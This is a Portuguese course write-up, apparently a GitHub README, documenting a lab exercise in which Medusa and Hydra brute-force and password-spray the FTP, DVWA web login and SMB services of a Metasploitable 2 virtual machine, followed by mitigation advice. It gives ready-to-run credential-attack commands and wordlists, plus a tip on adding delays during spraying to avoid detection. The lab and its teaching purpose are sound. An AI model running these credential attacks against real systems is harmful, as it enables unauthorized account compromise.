# Simulando um Ataque de Brute Force de Senhas com Medusa e Kali Linux

> **Desafio DIO** — Implementar, documentar e compartilhar um projeto prático de simulação de ataques de força bruta em **ambiente de laboratório controlado e autorizado**, utilizando **Kali Linux** e a ferramenta **Medusa** contra o alvo vulnerável **Metasploitable 2** (incluindo a aplicação web **DVWA**).

![Status](https://img.shields.io/badge/status-concluído-brightgreen)
![Ambiente](https://img.shields.io/badge/ambiente-laboratório%20controlado-blue)
![Ferramenta](https://img.shields.io/badge/ferramenta-Medusa%20v2.3-red)
![SO](https://img.shields.io/badge/SO-Kali%20Linux%202026.3-informational)

---

## Aviso Legal (Disclaimer)

Todo o conteúdo deste repositório foi produzido **exclusivamente para fins educacionais**, dentro de um **laboratório isolado**, sobre máquinas virtuais **de minha propriedade**, criadas justamente para serem alvo de testes de segurança (Metasploitable 2 e DVWA).

**Ataques de força bruta contra sistemas de terceiros sem autorização explícita e por escrito são crime** (no Brasil, enquadrável na Lei nº 12.737/2012 — "Lei Carolina Dieckmann" — e na LGPD, entre outras). Nunca aplique estas técnicas fora de um ambiente que você possui ou que tenha autorização formal para testar. O autor não se responsabiliza pelo uso indevido das informações aqui contidas.

---

## 📑 Índice

1. [Visão Geral e Objetivos de Aprendizagem](#-visão-geral-e-objetivos-de-aprendizagem)
2. [O que é um Ataque de Força Bruta?](#-o-que-é-um-ataque-de-força-bruta)
3. [A Ferramenta Medusa](#-a-ferramenta-medusa)
4. [Configuração do Ambiente de Laboratório](#-configuração-do-ambiente-de-laboratório)
5. [Fase 1 — Reconhecimento e Enumeração com Nmap](#-fase-1--reconhecimento-e-enumeração-com-nmap)
6. [Fase 2 — Força Bruta em FTP](#-fase-2--força-bruta-em-ftp)
7. [Fase 3 — Força Bruta em Formulário Web (DVWA)](#-fase-3--força-bruta-em-formulário-web-dvwa)
8. [Fase 4 — Password Spraying em SMB](#-fase-4--password-spraying-em-smb)
9. [Exploração de Ferramentas Complementares](#-exploração-de-ferramentas-complementares)
10. [📋 Resumo de TODOS os Comandos Utilizados](#-resumo-de-todos-os-comandos-utilizados)
11. [Recomendações de Mitigação](#-recomendações-de-mitigação)
12. [Reflexões e Aprendizados](#-reflexões-e-aprendizados)
13. [Estrutura do Repositório](#-estrutura-do-repositório)
14. [Referências](#-referências)

---

##  Visão Geral e Objetivos de Aprendizagem

Este projeto documenta, de ponta a ponta, a montagem de um laboratório de segurança ofensiva e a execução de três cenários clássicos de ataque de força bruta contra o Metasploitable 2 (`192.168.88.129`):

- **FTP** (porta 21) — serviço de transferência de arquivos (vsftpd 2.3.4);
- **Formulário Web** (HTTP, porta 80) — tela de login da aplicação **DVWA**;
- **SMB** (portas 139/445) — compartilhamento de arquivos (Samba), com enumeração prévia de usuários e técnica de *password spraying*.

Ao final, você será capaz de:

- ✅ Compreender como ataques de força bruta funcionam em diferentes serviços (FTP, Web, SMB);
- ✅ Utilizar o **Kali Linux** e o **Medusa** para auditoria de senhas em ambiente controlado;
- ✅ Entender os **limites de cada ferramenta** (por exemplo, por que o Medusa não é ideal para formulários web — veja a Fase 3);
- ✅ Documentar processos técnicos de forma clara e estruturada;
- ✅ Reconhecer vulnerabilidades comuns de autenticação e propor medidas de mitigação;
- ✅ Usar o **GitHub** como portfólio técnico.

---

##  O que é um Ataque de Força Bruta?

Um **ataque de força bruta** é uma técnica em que o atacante tenta adivinhar credenciais (usuário e/ou senha) testando **sistematicamente muitas combinações** até encontrar a correta. As principais variações são:

| Técnica | Descrição |
|---|---|
| **Força bruta pura** | Testa todas as combinações possíveis de caracteres. Lento, mas exaustivo. |
| **Ataque de dicionário** | Testa senhas de uma lista pré-definida (*wordlist*), ex.: `rockyou.txt`. Rápido contra senhas fracas. |
| **Credential stuffing** | Reutiliza pares usuário/senha vazados em outros serviços. |
| **Password spraying** | Testa **poucas senhas muito comuns** contra **muitos usuários**, evitando o bloqueio por excesso de tentativas em uma única conta. |

Neste projeto exploramos o **ataque de dicionário** (FTP e Web) e o **password spraying** (SMB).

---

## A Ferramenta Medusa

O **Medusa** (versão **2.3**, usada neste laboratório) é um *brute-forcer* de login paralelo, modular e rápido, mantido pela Foofus. Rodar `medusa` sem argumentos exibe toda a sintaxe:

![Sintaxe e verificação do Medusa](images/17-teste-medusa.png)

Suas principais características:

- **Paralelismo**: testa múltiplos hosts, usuários e serviços simultaneamente (threads);
- **Modular**: cada protocolo é um módulo (`ftp`, `ssh`, `http`, `smbnt`, `mysql`, etc.);
- **Flexível**: aceita alvos, usuários e senhas como valor único, lista ou arquivo.

### Principais parâmetros

| Parâmetro | Função |
|---|---|
| `-h` | Host alvo (IP único) |
| `-H` | Arquivo com lista de hosts |
| `-u` | Usuário único |
| `-U` | Arquivo com lista de usuários |
| `-p` | Senha única |
| `-P` | Arquivo com lista de senhas (wordlist) |
| `-M` | Módulo do serviço (`ftp`, `http`, `smbnt`, ...) |
| `-m` | Parâmetros extras do módulo (pode ser repetido) |
| `-t` | Número de logins testados simultaneamente (threads) |
| `-T` | Número de hosts testados simultaneamente |
| `-n` | Porta não-padrão |
| `-f` | Para o ataque ao encontrar a **primeira** credencial válida no host |
| `-F` | Para o ataque ao encontrar a primeira credencial válida em **qualquer** host |
| `-O` | Arquivo de saída (log) |
| `-v` | Nível de verbosidade |

> Listar módulos disponíveis: `medusa -d`
> Ajuda de um módulo específico: `medusa -M <modulo> -q`

---

## Configuração do Ambiente de Laboratório

### Componentes

| VM | Hipervisor | Papel | Credenciais padrão |
|---|---|---|---|
| **Kali Linux 2026.3** | VirtualBox | Atacante | `kali / kali` |
| **Metasploitable 2** | VMware Workstation | Alvo vulnerável (FTP, SMB, HTTP, ...) | `msfadmin / msfadmin` |
| **DVWA v1.0.7** | roda sobre o Metasploitable 2 | Aplicação web vulnerável | `admin / password` |

### Máquina atacante — Kali Linux (VirtualBox)

![VM Kali Linux no VirtualBox](images/01-vm-kali-virtualbox.jpg)

Primeiro teste de que a VM Kali estava operacional (editor de texto aberto no desktop):

![Primeiro teste da VM Kali](images/16-teste-vm.png)

### Máquina alvo — Metasploitable 2 (VMware Workstation)

![VM Metasploitable 2 no VMware](images/02-vm-metasploitable-vmware.jpg)

### Descobrindo o IP do alvo

No Metasploitable 2, após login com `msfadmin / msfadmin`, o comando `ip a` revela o endereço da interface `eth0`:

![ip a no Metasploitable](images/03-metasploitable-ip.jpg)

> **IP do alvo identificado: `192.168.88.129`** (rede `192.168.88.0/24`). Este IP é usado em todos os comandos a seguir.

### Validando a conectividade

A partir do Kali, um `ping` confirma que as duas VMs se enxergam na rede:

```bash
ping -c 3 192.168.88.129
```

![Ping entre Kali e Metasploitable](images/04-ping-kali-meta.png)

> **Dica de isolamento**: para um laboratório seguro, mantenha as VMs em uma **rede somente-hospedeiro (host-only)** ou **rede interna**, sem acesso à internet. O Metasploitable 2 é propositalmente vulnerável e **nunca** deve ser exposto a uma rede não confiável.

---

## Fase 1 — Reconhecimento e Enumeração com Nmap

Antes de atacar, precisamos saber **quais serviços estão abertos** no alvo. Fazemos uma varredura das portas de interesse com detecção de versão (`-sV`):

```bash
nmap -sV -p 21,22,80,445,139 192.168.88.129
```

| Flag | Significado |
|---|---|
| `-sV` | Detecta a versão dos serviços |
| `-p 21,22,80,445,139` | Varre apenas as portas de interesse (FTP, SSH, HTTP, SMB) |

![Varredura Nmap do alvo](images/05-nmap.png)

### Resultado obtido

```
PORT     STATE SERVICE     VERSION
21/tcp   open  ftp         vsftpd 2.3.4
22/tcp   open  ssh         OpenSSH 4.7p1 Debian 8ubuntu1 (protocol 2.0)
80/tcp   open  http        Apache httpd 2.2.8 ((Ubuntu) DAV/2)
139/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
445/tcp  open  netbios-ssn Samba smbd 3.X - 4.X (workgroup: WORKGROUP)
```

Confirmamos os três serviços-alvo: **FTP (21)**, **HTTP (80)** e **SMB (139/445)**.

---

## Fase 2 — Força Bruta em FTP

O serviço FTP (vsftpd 2.3.4) aceita autenticação por usuário/senha. Primeiro, uma conexão manual confirma que o serviço responde e pede credenciais:

```bash
ftp 192.168.88.129
```

![Conexão FTP manual](images/06-ftp-conexao.png)

### Criando as wordlists e executando o ataque

Criamos uma lista de usuários (`users.txt`) e de senhas (`pass.txt`) e disparamos o Medusa com o módulo `ftp`:

```bash
# Cria a lista de usuários
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt

# Cria a lista de senhas
echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt

# Ataque de força bruta no FTP
medusa -h 192.168.88.129 -U users.txt -P pass.txt -M ftp -t 6
```

| Parâmetro | Função |
|---|---|
| `-h 192.168.88.129` | Host alvo |
| `-U users.txt` | Lista de usuários a testar |
| `-P pass.txt` | Lista de senhas a testar |
| `-M ftp` | Módulo FTP |
| `-t 6` | 6 tentativas simultâneas |

![Ataque Medusa ao FTP e validação](images/07-medusa-ftp.png)

### Resultado

```
ACCOUNT FOUND: [ftp] Host: 192.168.88.129 User: msfadmin Password: msfadmin [SUCCESS]
```

Credencial descoberta: **`msfadmin / msfadmin`**. Em seguida, validamos o acesso real conectando via FTP — a resposta `230 Login successful.` confirma o acesso (ver a parte inferior do print acima).

---

## Fase 3 — Força Bruta em Formulário Web (DVWA)

> **Esta fase traz o aprendizado técnico mais importante do projeto:** entender por que a ferramenta certa importa.

A **DVWA (Damn Vulnerable Web Application) v1.0.7** roda no alvo em `http://192.168.88.129/dvwa/`. Após o login (`admin / password`), temos acesso ao painel:

![Página inicial da DVWA](images/08-dvwa-home.png)

### Passo 1 — Analisar o formulário de login

Usando as **Ferramentas de Desenvolvedor do navegador** (aba *Network*), inspecionamos a requisição de login. Vemos que o formulário envia os campos `username`, `password` e `Login` via método **POST** para `login.php`, e que uma tentativa inválida retorna a mensagem **"Login failed"**:

![Análise do formulário com DevTools](images/09-dvwa-form-devtools.png)

### Passo 2 — Tentativa com Medusa (e a lição aprendida) ⚠️

A intuição seria usar o módulo `http` do Medusa. Mas, ao consultar as opções do módulo com `medusa -M http -q`, descobrimos algo importante:

![Opções do módulo http do Medusa](images/10-medusa-http-modulo.png)

> O módulo `http` do Medusa foi feito para **autenticação HTTP nativa** (BASIC / DIGEST / NTLM) — ele aceita opções como `DIR`, `METHOD`, `AUTH`, `USER-AGENT` e `CUSTOM-HEADER`, mas **não possui suporte a campos de formulário** (`FORM`, `PAGE`, `FAIL`).

Ao tentar forçar a sintaxe de formulário, o Medusa rejeita as opções e, pior, **marca todas as tentativas como `[SUCCESS]`** (falsos positivos), porque o servidor sempre responde HTTP 200/302:

```bash
# ❌ TENTATIVA QUE NÃO FUNCIONA (gera falsos positivos)
medusa -h 192.168.88.129 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```

![Medusa gerando falsos positivos no formulário](images/11-medusa-http-falsos-positivos.png)

Repare nos avisos `WARNING: Invalid method: FORM / PAGE / FAIL` e em como **todos** os pares usuário/senha aparecem como `[SUCCESS]` — um resultado claramente incorreto.

>**Conclusão:** para **autenticação baseada em formulário web**, a ferramenta adequada é o **Hydra** (ou o Burp Suite Intruder), que entende `http-post-form` / `http-get-form` e detecta a string de falha. O Medusa brilha em serviços como FTP, SSH e SMB.

### Passo 3 — A abordagem correta com Hydra

O **Hydra** possui o módulo `http-post-form`, próprio para formulários. O assistente (`hydra -h` / wizard) mostra os serviços suportados:

![Serviços suportados pelo Hydra](images/12-hydra-wizard.png)

Comando recomendado para o formulário de **Brute Force** da DVWA (que usa GET), com o cookie de sessão:

```bash
hydra -l admin -P pass.txt 192.168.88.129 \
  http-get-form "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=SEU_COOKIE; security=low"
```

Para o formulário de login principal (`login.php`, que usa POST), a sintaxe seria `http-post-form` com a string de falha `Login failed`:

```bash
hydra -l admin -P pass.txt 192.168.88.129 \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```

Estrutura do parâmetro (campos separados por `:`):
1. **Caminho** do formulário;
2. **Parâmetros** POST/GET com `^USER^` e `^PASS^` como marcadores;
3. **String de falha** (quando ela aparece na resposta, o login falhou);
4. `H=` → cabeçalhos extras (como o cookie de sessão), quando necessário.

---

##  Fase 4 — Password Spraying em SMB

No SMB, em vez de martelar uma única conta (o que dispara alarmes/bloqueios), fazemos **password spraying**: enumeramos os usuários reais e testamos **poucas senhas comuns** contra **todos** eles.

### Passo 1 — Enumerar usuários com enum4linux

```bash
enum4linux -U 192.168.88.129
```

O `enum4linux` lista dezenas de contas locais do alvo (via RID cycling e `enumdomusers`), além dos compartilhamentos:

![Enumeração SMB com enum4linux](images/13-enum4linux.png)

Entre os usuários revelados: `msfadmin`, `user`, `service`, `root`, `postgres`, `ftp`, `sys`, `klog`, `www-data`, entre outros.

### Passo 2 — Validar acesso e listar compartilhamentos com smbclient

```bash
smbclient -L //192.168.88.129 -U msfadmin
```

Com a senha **errada**, o servidor retorna `NT_STATUS_LOGON_FAILURE`; com a senha **correta**, lista os compartilhamentos (Samba 3.0.20-Debian):

![Listagem de shares com smbclient](images/14-smbclient.png)

```
Sharename   Type   Comment
---------   ----   -------
print$      Disk   Printer Drivers
tmp         Disk   oh noes!
opt         Disk
IPC$        IPC    IPC Service (metasploitable server (Samba 3.0.20-Debian))
ADMIN$      IPC    IPC Service (metasploitable server (Samba 3.0.20-Debian))
msfadmin    Disk   Home Directories
```

### Passo 3 — Password spraying com Medusa (módulo `smbnt`)

```bash
# Lista reduzida de usuários-alvo
echo -e "user\nmsfadmin\nservice" > smb_users.txt

# Poucas senhas muito comuns (spraying)
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt

# Password spraying no SMB
medusa -h 192.168.88.129 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```

![Password spraying SMB com Medusa](images/15-medusa-smb-spray.png)

### Resultado

```
ACCOUNT FOUND: [smbnt] Host: 192.168.88.129 User: msfadmin Password: msfadmin [SUCCESS (ADMIN$ - Access Allowed)]
```

Credencial válida confirmada no SMB: **`msfadmin / msfadmin`**, com acesso ao compartilhamento administrativo `ADMIN$`.

>  **Boas práticas de spraying**: use baixa concorrência e um **conjunto pequeno** de senhas muito comuns, respeitando a política de bloqueio de contas. Em um cenário realista, insere-se um *delay* entre as rodadas para permanecer furtivo.

---

##  Exploração de Ferramentas Complementares

Além do Medusa, o laboratório serviu para conhecer outras ferramentas de auditoria de credenciais disponíveis no Kali Linux, entendendo o papel de cada uma:

| Ferramenta | Para que serve | Print |
|---|---|---|
| **John the Ripper** | Quebra de **hashes** de senha offline (não é brute force de rede) | ![John](images/18-teste-john.png) |
| **Ncrack** | Brute force de rede focado em **SSH, RDP, FTP, HTTP(S), SMB, VNC** e outros | ![Ncrack](images/19-teste-ncrack.png) |
| **Patator** | *Framework* multiuso de brute force (FTP, SSH, SMB, MySQL, DNS, ZIP, etc.) | ![Patator](images/20-teste-patator.png) |
| **WPScan** | Scanner específico de **WordPress** (enumeração e brute force de usuários/plugins) | ![WPScan](images/21-teste-wpscan.png) |

> Essa comparação reforça a lição da Fase 3: **cada ferramenta tem seu ponto forte**. Escolher a ferramenta certa para o serviço certo é parte essencial do trabalho.

---

##  Resumo de TODOS os Comandos Utilizados

Lista consolidada de cada comando executado no laboratório, agrupado por fase, com a explicação do que faz.

###  Preparação e Reconhecimento

```bash
# Descobrir o IP do alvo (executado dentro do Metasploitable 2)
ip a
```
> Exibe as interfaces de rede e endereços IP. Revelou o alvo em `192.168.88.129`.

```bash
# Testar conectividade entre atacante (Kali) e alvo (Metasploitable)
ping -c 3 192.168.88.129
```
> Envia 3 pacotes ICMP. Confirma que as VMs se comunicam na mesma rede.

```bash
# Varredura de portas e detecção de versões dos serviços
nmap -sV -p 21,22,80,445,139 192.168.88.129
```
> `-sV` detecta a versão de cada serviço; `-p` limita às portas de interesse (FTP, SSH, HTTP, SMB).

```bash
# Verificar se o Medusa está instalado e ver sua sintaxe
medusa
```
> Sem argumentos, o Medusa imprime a lista completa de parâmetros.

### Fase 2 — FTP

```bash
# Conexão manual para confirmar o serviço FTP
ftp 192.168.88.129
```
> Abre uma sessão FTP interativa; o servidor pede usuário e senha.

```bash
# Criar a wordlist de usuários
echo -e "user\nmsfadmin\nadmin\nroot" > users.txt
```
> `echo -e` interpreta `\n` como quebra de linha, gerando um usuário por linha.

```bash
# Criar a wordlist de senhas
echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt
```
> Mesma técnica para a lista de senhas.

```bash
# Ataque de força bruta no FTP
medusa -h 192.168.88.129 -U users.txt -P pass.txt -M ftp -t 6
```
> Testa cada usuário contra cada senha no serviço FTP, com 6 threads. Encontrou `msfadmin / msfadmin`.

### Fase 3 — Formulário Web (DVWA)

```bash
# Consultar as opções do módulo http do Medusa
medusa -M http -q
```
> Mostra que o módulo `http` só suporta autenticação HTTP (BASIC/DIGEST/NTLM), **não** formulários.

```bash
#  Tentativa (não funcional) de brute force no formulário com Medusa
medusa -h 192.168.88.129 -U users.txt -P pass.txt -M http \
  -m PAGE:'/dvwa/login.php' \
  -m FORM:'username=^USER^&password=^PASS^&Login=Login' \
  -m 'FAIL=Login failed' -t 6
```
> Gera `WARNING: Invalid method` e falsos positivos — demonstra a limitação da ferramenta.

```bash
# Abordagem correta com Hydra (formulário via GET — página Brute Force da DVWA)
hydra -l admin -P pass.txt 192.168.88.129 \
  http-get-form "/dvwa/vulnerabilities/brute/index.php:username=^USER^&password=^PASS^&Login=Login:Username and/or password incorrect:H=Cookie: PHPSESSID=SEU_COOKIE; security=low"
```
> Usa o módulo `http-get-form` do Hydra, que entende formulários e a string de falha.

```bash
#  Abordagem correta com Hydra (formulário via POST — login.php)
hydra -l admin -P pass.txt 192.168.88.129 \
  http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"
```
> Variante `http-post-form` para o login principal da DVWA.

###  Fase 4 — SMB

```bash
# Enumerar usuários e compartilhamentos SMB
enum4linux -U 192.168.88.129
```
> `-U` foca na enumeração de usuários do alvo.

```bash
# Listar compartilhamentos autenticando como msfadmin
smbclient -L //192.168.88.129 -U msfadmin
```
> `-L` lista os shares; pede a senha do usuário informado.

```bash
# Criar wordlists para o spraying
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```
> Poucos usuários e poucas senhas comuns — característica do password spraying.

```bash
# Password spraying no SMB
medusa -h 192.168.88.129 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50
```
> Módulo `smbnt`; `-t 2` (baixa concorrência) e `-T 50` (hosts simultâneos). Encontrou `msfadmin / msfadmin` com acesso ao `ADMIN$`.

###  Ferramentas complementares (verificação)

```bash
john        # John the Ripper — quebra de hashes offline
ncrack      # Ncrack — brute force de rede (SSH/RDP/FTP/HTTP/SMB...)
patator     # Patator — framework multiuso de brute force
wpscan      # WPScan — scanner de WordPress
```
> Comandos usados apenas para confirmar a instalação e conhecer as opções de cada ferramenta.

---

##  Recomendações de Mitigação

O objetivo final de qualquer teste ofensivo é **melhorar a defesa**. Contra ataques de força bruta:

| Controle | Como ajuda |
|---|---|
| **Senhas fortes e únicas** | Mínimo 12+ caracteres, com complexidade; inviabiliza ataques de dicionário. As credenciais encontradas (`msfadmin/msfadmin`) são o exemplo clássico do que **nunca** fazer. |
| **Autenticação multifator (MFA/2FA)** | A senha sozinha deixa de ser suficiente — o controle mais eficaz. |
| **Bloqueio de conta (account lockout)** | Bloqueia a conta após N tentativas falhas (ex.: 5), frustrando força bruta pura. |
| **Rate limiting / throttling** | Atrasa progressivamente as tentativas por IP/usuário. |
| **CAPTCHA** | Barra automação em formulários web após algumas falhas. |
| **Monitoramento e alertas (SIEM)** | Detecta picos de falhas de login e dispara resposta. |
| **Fail2ban** | Bane IPs automaticamente após tentativas repetidas (SSH/FTP). |
| **Desabilitar serviços desnecessários** | Menos serviços expostos = menor superfície de ataque (ex.: desligar FTP/Telnet). |
| **Troca de credenciais padrão** | Nunca manter `admin/password`, `msfadmin/msfadmin`, etc. |
| **Segmentação de rede / VPN** | Não expor serviços administrativos (SMB, RDP) diretamente à internet. |

### Exemplo prático — Fail2ban para FTP/SSH

```bash
sudo apt install fail2ban
sudo systemctl enable --now fail2ban
# Habilitar jails em /etc/fail2ban/jail.local (ex.: [sshd] enabled = true, maxretry = 5, bantime = 1h)
```

---

##  Reflexões e Aprendizados

- **Enumeração é tudo**: o Nmap e o enum4linux fizeram metade do trabalho. Sem conhecer serviços e usuários, o Medusa seria um tiro no escuro.
- **A ferramenta certa para o alvo certo**: a Fase 3 foi a lição mais valiosa. Insistir no Medusa contra um formulário web gerou **falsos positivos**. Entender que formulários pedem Hydra (`http-post-form`) — e por quê — vale mais do que decorar comandos.
- **A qualidade da wordlist define o resultado**: senhas padrão e óbvias caem em segundos, o que mostra na prática por que políticas de senha forte são inegociáveis.
- **Força bruta é barulhenta**: cada tentativa gera logs. Um bom monitoramento detectaria o ataque rapidamente — reforçando o valor de SIEM e alertas.
- **Password spraying é furtivo por design**: ao testar poucas senhas contra muitos usuários, evita bloqueios por conta. Lembra que o *account lockout* sozinho não resolve.
- **Defesa em camadas**: nenhum controle isolado basta. Senha forte **+** MFA **+** lockout **+** monitoramento, juntos, tornam o ataque inviável.
- **Ética e legalidade**: a mesma técnica que se aprende em laboratório é crime fora dele. O valor do profissional está na autorização e na responsabilidade.

---

## Estrutura do Repositório

```
medusa-brute-force-dio/
├── README.md                  # esta documentação
├── wordlists/
│   ├── users.txt              # usuários (FTP)
│   ├── pass.txt               # senhas (FTP / Web)
│   ├── smb_users.txt          # usuários (SMB spraying)
│   └── senhas_spray.txt       # senhas comuns (SMB spraying)
├── scripts/
│   ├── enumeracao.sh          # automação do reconhecimento (Nmap + enum SMB)
│   └── ataque_medusa.sh       # automação dos cenários de ataque
└── images/                    # 21 capturas de tela do laboratório
    ├── 01-vm-kali-virtualbox.jpg
    ├── 02-vm-metasploitable-vmware.jpg
    ├── 03-metasploitable-ip.jpg
    ├── 04-ping-kali-meta.png
    ├── 05-nmap.png
    ├── 06-ftp-conexao.png
    ├── 07-medusa-ftp.png
    ├── 08-dvwa-home.png
    ├── 09-dvwa-form-devtools.png
    ├── 10-medusa-http-modulo.png
    ├── 11-medusa-http-falsos-positivos.png
    ├── 12-hydra-wizard.png
    ├── 13-enum4linux.png
    ├── 14-smbclient.png
    ├── 15-medusa-smb-spray.png
    ├── 16-teste-vm.png
    ├── 17-teste-medusa.png
    ├── 18-teste-john.png
    ├── 19-teste-ncrack.png
    ├── 20-teste-patator.png
    └── 21-teste-wpscan.png
```

---

##  Referências

- [Kali Linux – Site Oficial](https://www.kali.org/)
- [Medusa – Documentação (Foofus)](http://www.foofus.net/jmk/medusa/medusa.html)
- [DVWA – Damn Vulnerable Web Application](https://github.com/digininja/DVWA)
- [Metasploitable 2 – Rapid7](https://docs.rapid7.com/metasploit/metasploitable-2/)
- [Nmap – Manual Oficial](https://nmap.org/book/)
- [Hydra – THC](https://github.com/vanhauser-thc/thc-hydra)
- [OWASP – Brute Force Attack](https://owasp.org/www-community/attacks/Brute_force_attack)

---

<div align="center">

*Projeto desenvolvido como parte do desafio da **Digital Innovation One (DIO)** — Curso de Cibersegurança.*
*Ambiente 100% controlado, isolado e autorizado. 🧪*

</div>
